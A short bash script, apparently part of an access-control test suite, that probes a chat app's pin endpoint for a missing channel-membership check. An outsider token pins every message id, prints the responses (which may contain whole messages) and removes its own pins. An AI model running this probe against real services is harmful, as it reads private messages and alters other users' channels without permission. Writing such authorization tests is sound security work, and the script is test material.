#!/usr/bin/env bash
# Attack: pin a message in a channel the outsider is not in.
#
# POST /api/messages/{id}/pin answers with the pin, and some apps include the
# whole message. Like reactions, it is a write route keyed by message id, so the
# channel membership check is easy to miss. The outsider pins each message id,
# keeps the response, and removes the pin again only when the response says the
# pin is its own, so pins the victims made are left alone.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider); me=$(my_id "$t")
for m in $(message_ids "$t"); do
  r=$(api "$t" POST "/api/messages/$m/pin")
  printf '%s\n' "$r"
  mine=$(printf '%s' "$r" | python3 -c 'import sys,json
try: print((json.load(sys.stdin).get("pin") or {}).get("pinned_by"))
except Exception: print("")')
  [ -n "$me" ] && [ "$mine" = "$me" ] && api "$t" DELETE "/api/messages/$m/pin" >/dev/null
done | flags
